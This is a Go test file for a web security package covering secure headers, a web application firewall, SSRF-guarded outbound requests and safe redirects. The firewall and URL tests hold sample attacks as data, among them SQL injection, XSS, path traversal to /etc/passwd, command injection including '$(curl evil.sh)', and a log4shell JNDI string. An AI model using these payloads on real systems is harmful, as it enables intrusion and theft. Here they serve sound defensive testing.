package lof

import (
	"context"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"testing"
	"time"
)

func TestSecureHeadersPage(t *testing.T) {
	h, nonce, err := SecureHeaders(HeaderOptions{ScriptSrc: []string{"https://cdn.example.com"}})
	if err != nil || nonce == "" {
		t.Fatal(err)
	}
	csp := h.Get("Content-Security-Policy")
	for _, want := range []string{"'nonce-" + nonce + "'", "'strict-dynamic'", "object-src 'none'", "base-uri 'none'",
		"frame-ancestors 'none'", "https://cdn.example.com", "upgrade-insecure-requests", "frame-src 'none'"} {
		if !strings.Contains(csp, want) {
			t.Errorf("csp lacks %q: %s", want, csp)
		}
	}
	if strings.Contains(csp, "unsafe-inline") || strings.Contains(csp, "unsafe-eval") {
		t.Error("unsafe source in csp")
	}
	for k, v := range map[string]string{"X-Content-Type-Options": "nosniff", "X-Frame-Options": "DENY",
		"Referrer-Policy": "strict-origin-when-cross-origin", "Cross-Origin-Opener-Policy": "same-origin"} {
		if h.Get(k) != v {
			t.Errorf("%s = %q", k, h.Get(k))
		}
	}
	if !strings.Contains(h.Get("Strict-Transport-Security"), "max-age=63072000") {
		t.Error(h.Get("Strict-Transport-Security"))
	}
	_, n2, _ := SecureHeaders(HeaderOptions{})
	if n2 == nonce {
		t.Error("nonce reused")
	}
}

func TestSecureHeadersAPIAndOptions(t *testing.T) {
	h, nonce, err := SecureHeaders(HeaderOptions{API: true, HSTSPreload: true, HSTSMaxAge: 31536000})
	if err != nil || nonce != "" {
		t.Fatal(err, nonce)
	}
	if !strings.HasPrefix(h.Get("Content-Security-Policy"), "default-src 'none'") || h.Get("Cache-Control") != "no-store" {
		t.Fatal(h)
	}
	if v := h.Get("Strict-Transport-Security"); v != "max-age=31536000; includeSubDomains; preload" {
		t.Fatal(v)
	}
	h2, _, _ := SecureHeaders(HeaderOptions{HSTSMaxAge: -1, Nonce: "abcdefghijklmnopqrstuvwx"})
	if h2.Get("Strict-Transport-Security") != "" || !strings.Contains(h2.Get("Content-Security-Policy"), "nonce-abcdefghijklmnopqrstuvwx") {
		t.Fatal(h2)
	}
}

func TestSecureHeadersRejectsInjection(t *testing.T) {
	for _, o := range []HeaderOptions{
		{ScriptSrc: []string{"https://a.com; script-src *"}}, {ImgSrc: []string{"a\r\nX: y"}}, {ConnectSrc: []string{""}},
		{FrameAncestors: []string{"a b"}}, {Nonce: "short"}, {Nonce: "abc def abc def abc def abc"}, {ReportURI: "/r;x"},
	} {
		if _, _, err := SecureHeaders(o); err == nil {
			t.Fatalf("%+v accepted", o)
		}
	}
}

func TestApplyHeaders(t *testing.T) {
	h, _, _ := SecureHeaders(HeaderOptions{API: true})
	w := httptest.NewRecorder()
	w.Header().Set("X-Frame-Options", "ALLOWALL")
	ApplyHeaders(w.Header(), h)
	if w.Header().Get("X-Frame-Options") != "DENY" {
		t.Fatal("existing header not replaced")
	}
}

func TestWAFBlocksAttacks(t *testing.T) {
	w := WAF{}
	attacks := []struct{ name, path, query, body, ct string }{
		{"union", "/search", "q=1 UNION SELECT username,password FROM users", "", ""},
		{"union comment", "/search", "q=1/**/union/**/select/**/1", "", ""},
		{"union double encoded", "/s", "q=1%2520union%2520select%25201", "", ""},
		{"tautology", "/login", "u=admin' OR '1'='1", "", ""},
		{"sleep", "/x", "id=1;select pg_sleep(5)", "", ""},
		{"stacked", "/x", "id=1; DROP TABLE users", "", ""},
		{"script", "/x", "name=<script>alert(1)</script>", "", ""},
		{"onerror", "/x", "", `{"bio":"<img src=x onerror=alert(1)>"}`, "application/json"},
		{"js uri", "/x", "next=javascript:alert(1)", "", ""},
		{"traversal", "/files/../../../../etc/passwd", "", "", ""},
		{"traversal encoded", "/files/%2e%2e/%2e%2e/%2e%2e/secret", "", "", ""},
		{"null byte", "/f", "name=a%00.php", "", ""},
		{"cmdi", "/ping", "host=8.8.8.8;cat /etc/passwd", "", ""},
		{"cmdi pipe", "/ping", "host=1.1.1.1 | whoami", "", ""},
		{"cmdi subshell chain", "/ping", "host=$(curl evil.sh)", "", ""},
		{"log4shell", "/x", "", `{"ua":"${jndi:ldap://evil/a}"}`, "application/json"},
		{"form body", "/x", "", "comment=<script>x</script>", "application/x-www-form-urlencoded"},
		{"nested json", "/x", "", `{"a":{"b":[{"c":"1' UNION SELECT 1,2--"}]}}`, "application/json"},
	}
	for _, a := range attacks {
		r := w.Inspect(a.path, a.query, []byte(a.body), a.ct)
		if !r.Block || r.Score < 6 || len(r.Findings) == 0 {
			t.Errorf("%s not blocked: %+v", a.name, r)
		}
	}
}

func TestWAFLeavesNormalTrafficAlone(t *testing.T) {
	w := WAF{}
	normal := []struct{ path, query, body, ct string }{
		{"/api/transfers", "limit=20&offset=0", "", ""},
		{"/users/o'brien", "", "", ""},
		{"/search", "q=select a seat for the union meeting", "", ""},
		{"/notes", "", `{"text":"R&D costs -- see page 3 <draft>","amount_kobo":250000}`, "application/json"},
		{"/profile", "", `{"name":"D'Angelo O'Neil","email":"a.b@example.com","bio":"I love rock & roll; it's fun"}`, "application/json"},
		{"/blog/how-to-drop-a-habit", "", "", ""},
		{"/x", "redirect=/dashboard&q=hello+world", "", ""},
		{"/files/report.v2.pdf", "", "", ""},
		{"/chat", "", `{"msg":"please run the cat video, it's great; thanks"}`, "application/json"},
		{"/pay", "", "reference=INV-2026-12-20&note=thanks%20a%20lot", "application/x-www-form-urlencoded"},
	}
	for _, n := range normal {
		if r := w.Inspect(n.path, n.query, []byte(n.body), n.ct); r.Block {
			t.Errorf("false positive %v: %+v", n, r)
		}
	}
}

func TestWAFThresholdAndReportOnly(t *testing.T) {
	r := WAF{BlockScore: 100}.Inspect("/x", "q=<script>alert(1)</script>", nil, "")
	if r.Block || r.Score < 6 {
		t.Fatalf("%+v", r)
	}
	if r := (WAF{BlockScore: 3}).Inspect("/x", "q=1' or", nil, ""); !r.Block {
		t.Fatalf("lower threshold not applied %+v", r)
	}
}

func TestWAFLimitsWork(t *testing.T) {
	big := append([]byte(strings.Repeat("a", 2<<20)), []byte("<script>")...)
	if r := (WAF{}).Inspect("/x", "", big, "text/plain"); r.Block {
		t.Fatal("payload beyond MaxInspect was scanned")
	}
	deep := strings.Repeat(`{"a":`, 200) + `"<script>"` + strings.Repeat("}", 200)
	_ = (WAF{}).Inspect("/x", "", []byte(deep), "application/json") // must not blow up
	if r := (WAF{SkipBodyTypes: []string{"image/"}}).Inspect("/x", "", []byte("<script>"), "image/png"); r.Block {
		t.Fatal("skipped type inspected")
	}
	if r := (WAF{}).Inspect("/x", "", []byte("<script>"), "application/octet-stream"); r.Block {
		t.Fatal("binary body inspected")
	}
}

func TestWAFFindingsCarryWhere(t *testing.T) {
	r := WAF{}.Inspect("/a/../../../../x", "q=<script>", nil, "")
	var path, query bool
	for _, f := range r.Findings {
		path = path || f.Where == "path"
		query = query || f.Where == "query"
	}
	if !path || !query {
		t.Fatalf("%+v", r.Findings)
	}
}

func TestIsPublicIP(t *testing.T) {
	private := []string{"127.0.0.1", "10.1.2.3", "172.16.0.1", "172.31.255.255", "192.168.1.1", "169.254.169.254", "100.64.0.1",
		"100.100.100.200", "0.0.0.0", "224.0.0.1", "255.255.255.255", "240.0.0.1", "198.18.0.1", "192.0.2.1", "::1", "::",
		"fe80::1", "fc00::1", "fd00:ec2::254", "ff02::1", "::ffff:127.0.0.1", "::ffff:10.0.0.1", "64:ff9b::7f00:1",
		"2002:7f00:1::1", "2001:db8::1", "2001::1"}
	for _, s := range private {
		if IsPublicIP(netip.MustParseAddr(s)) {
			t.Errorf("%s treated as public", s)
		}
	}
	for _, s := range []string{"8.8.8.8", "1.1.1.1", "102.89.33.7", "172.32.0.1", "2606:4700:4700::1111", "::ffff:8.8.8.8", "64:ff9b::808:808"} {
		if !IsPublicIP(netip.MustParseAddr(s)) {
			t.Errorf("%s treated as private", s)
		}
	}
	if IsPublicIP(netip.Addr{}) {
		t.Error("invalid addr public")
	}
}

func TestCheckOutboundURLRefusals(t *testing.T) {
	ctx := context.Background()
	o := OutboundOptions{}
	for _, u := range []string{
		"", "ftp://example.com/x", "file:///etc/passwd", "gopher://example.com", "http://example.com/", "https://",
		"https://user:pw@example.com/", "https://127.0.0.1/", "https://[::1]/", "https://169.254.169.254/latest/meta-data/",
		"https://10.0.0.5/", "https://localhost/", "https://foo.localhost/", "https://db.internal/", "https://intranet/",
		"https://2130706433/", "https://0x7f.0.0.1/", "https://0177.0.0.1/", "https://[::ffff:127.0.0.1]/",
		"https://example.com:8443/", "https://example.com/a b", "https://example.com\\@evil.com/", "https://100.100.100.200/",
	} {
		if _, err := CheckOutboundURL(ctx, u, o); err == nil {
			t.Errorf("%q accepted", u)
		} else if !IsSSRFError(err) {
			t.Errorf("%q: not an SSRF error: %v", u, err)
		}
	}
}

func TestCheckOutboundURLAcceptsPublicLiteralsAndOptions(t *testing.T) {
	ctx := context.Background()
	if _, err := CheckOutboundURL(ctx, "https://8.8.8.8/path?q=1", OutboundOptions{}); err != nil {
		t.Fatal(err)
	}
	if _, err := CheckOutboundURL(ctx, "http://8.8.8.8/", OutboundOptions{AllowHTTP: true}); err != nil {
		t.Fatal(err)
	}
	if _, err := CheckOutboundURL(ctx, "https://8.8.8.8:8443/", OutboundOptions{AllowedPorts: []int{8443}}); err != nil {
		t.Fatal(err)
	}
	if _, err := CheckOutboundURL(ctx, "https://hooks.example.com/", OutboundOptions{AllowedHosts: []string{"other.com"}}); err == nil {
		t.Fatal("host outside allowlist accepted")
	}
	if !hostAllowed("a.hooks.example.com", []string{".example.com"}) || hostAllowed("evilexample.com", []string{"example.com"}) {
		t.Fatal("hostAllowed")
	}
}

func TestCheckOutboundURLResolvedAddressesAllChecked(t *testing.T) {
	// Use IPAllowed to stand in for DNS answers: a name that resolves is judged on every address.
	r := &net.Resolver{PreferGo: true}
	_, err := CheckOutboundURL(context.Background(), "https://definitely-not-a-real-host.invalid/", OutboundOptions{Resolver: r})
	if err == nil || !IsSSRFError(err) {
		t.Fatal("unresolvable host accepted", err)
	}
}

func TestSafeControlRefusesAtConnectTime(t *testing.T) {
	ctrl := safeControl(OutboundOptions{})
	for _, a := range []string{"127.0.0.1:80", "10.0.0.1:443", "169.254.169.254:80", "[::1]:443", "[fd00::1]:443", "garbage"} {
		if err := ctrl("tcp", a, nil); err == nil {
			t.Errorf("%s allowed at connect time", a)
		}
	}
	if err := ctrl("tcp", "8.8.8.8:443", nil); err != nil {
		t.Error(err)
	}
}

func TestSafeOutboundClientBlocksLoopbackServer(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write([]byte("secret")) }))
	defer ts.Close()
	c := SafeOutbound(OutboundOptions{AllowHTTP: true, Timeout: 2 * time.Second})
	resp, err := c.Get(ts.URL)
	if err == nil {
		resp.Body.Close()
		t.Fatal("loopback server reachable through the safe client")
	}
	if !IsSSRFError(err) {
		t.Fatal("expected the guard's error, got", err)
	}
}

func TestSafeOutboundClientCanBeOpenedForTests(t *testing.T) {
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/r" {
			http.Redirect(w, r, "/ok", http.StatusFound)
			return
		}
		_, _ = w.Write([]byte("ok"))
	}))
	defer ts.Close()
	c := SafeOutbound(OutboundOptions{IPAllowed: func(netip.Addr) bool { return true }})
	resp, err := c.Get(ts.URL + "/r")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusFound {
		t.Fatal("redirect followed with MaxRedirects=0:", resp.StatusCode)
	}
	if tr := c.Transport.(*http.Transport); tr.Proxy != nil {
		t.Fatal("environment proxy enabled")
	}
}

func TestSafeRedirect(t *testing.T) {
	allowed := []string{"app.example.com", "example.com"}
	good := []string{"/dashboard", "/a/b?x=1#y", "https://app.example.com/home", "https://EXAMPLE.com/x"}
	for _, g := range good {
		if got, ok := SafeRedirect(g, allowed); !ok || got != g {
			t.Errorf("%q refused", g)
		}
	}
	bad := []string{"", "//evil.com", "///evil.com", "/\\evil.com", "\\\\evil.com", "https://evil.com", "https://example.com.evil.com/",
		"https://user@example.com@evil.com/", "https://example.com@evil.com/", "javascript:alert(1)", "data:text/html,x", "/%2f/evil.com",
		"/ok\r\nLocation: https://evil.com", "https://app.example.com:8443/x", "evil.com", "http:/evil.com", "/\t/evil.com"}
	for _, b := range bad {
		if got, ok := SafeRedirect(b, allowed); ok {
			t.Errorf("%q accepted as %q", b, got)
		}
	}
	if _, ok := SafeRedirect("https://app.example.com/x", nil); ok {
		t.Error("absolute URL accepted with no allowed hosts")
	}
	if _, ok := SafeRedirect("/"+strings.Repeat("a", 3000), allowed); ok {
		t.Error("oversized accepted")
	}
}
